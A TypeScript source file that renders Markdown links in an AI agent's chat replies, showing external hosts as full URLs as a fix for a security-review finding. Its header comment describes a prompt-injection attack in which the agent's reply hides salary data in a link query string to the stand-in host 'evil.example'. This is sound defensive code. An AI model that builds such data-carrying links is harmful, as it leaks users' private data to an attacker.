/**
 * Links in the Agent's replies (security review 2026-11-29 finding 10:
 * one-click exfiltration). A prompt-injected reply could hide data in a
 * link's query string behind friendly text ("[Open the report](https://evil
 * .example/?d=<salary data>)"). Links to the app itself (same-site paths, its
 * own host) render as written; any other host is shown as its FULL URL, so
 * the person sees exactly where a click goes and what it carries.
 *
 * Pure and client-safe.
 */

export interface ChatLink {
  href: string
  /** Another host than the app's: render the full URL as the visible text. */
  external: boolean
}

/** The link to render for a Markdown link target, or null (not http(s) / a same-site path). */
export function chatLink(href: string, appHost: string | null | undefined): ChatLink | null {
  const target = String(href ?? '').trim()
  if (target.startsWith('/') && !target.startsWith('//') && !target.startsWith('/\\')) return { href: target, external: false }
  if (!/^https?:\/\//i.test(target)) return null
  let host: string
  try { host = new URL(target).host.toLowerCase() } catch { return null }
  return { href: target, external: !appHost || host !== appHost.toLowerCase() }
}
